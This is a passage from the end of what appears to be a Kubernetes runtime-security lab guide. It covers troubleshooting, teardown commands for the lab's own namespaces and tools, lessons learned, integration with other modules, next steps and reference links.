**Solution**: Verify pod labels match selector, check AppArmor/SELinux status

### Issue: Response engine not triggering

**Diagnosis**:
```bash
kubectl logs -n security-monitoring -l app=response-engine
```

**Solution**: Check webhook URL in Falcosidekick config, network policies

## Cleanup

```bash
# Delete test workloads
kubectl delete namespace sandbox

# Delete monitoring
kubectl delete namespace security-monitoring

# Delete KubeArmor
kubectl delete -f https://raw.githubusercontent.com/kubearmor/KubeArmor/main/deployments/k8s/kubearmor.yaml

# Delete Tetragon
helm uninstall tetragon -n kube-system
```

## Key Learnings

1. **Layered detection** - No single tool catches everything
2. **Automation critical** - Human response too slow
3. **Forensics essential** - Need evidence for investigation
4. **False positives happen** - Tune rules iteratively
5. **Test defenses** - Assume breach, validate response
6. **Compliance continuous** - Not one-time check

## Integration with Other Modules

- **Module 02 (Networking)**: Network policies for quarantine
- **Module 03 (Security)**: Vault for secrets, OPA for policies
- **Module 04 (Observability)**: Grafana dashboards, Loki logs
- **Module 06 (GitOps)**: Policy-as-code in Git

## Next Steps

1. Implement ML-based anomaly detection
2. Add SIEM integration (Splunk, Elastic Security)
3. Build attack simulation framework (Chaos Engineering for Security)
4. Create security metrics (MTTD, MTTR)
5. Automate compliance scanning

## References

- [Falco Rules](https://github.com/falcosecurity/rules)
- [KubeArmor Documentation](https://docs.kubearmor.io)
- [Cilium Tetragan](https://github.com/cilium/tetragon)
- [MITRE ATT&CK for Containers](https://attack.mitre.org/matrices/enterprise/containers/)
- [CIS Kubernetes Benchmark](https://www.cisecurity.org/benchmark/kubernetes)
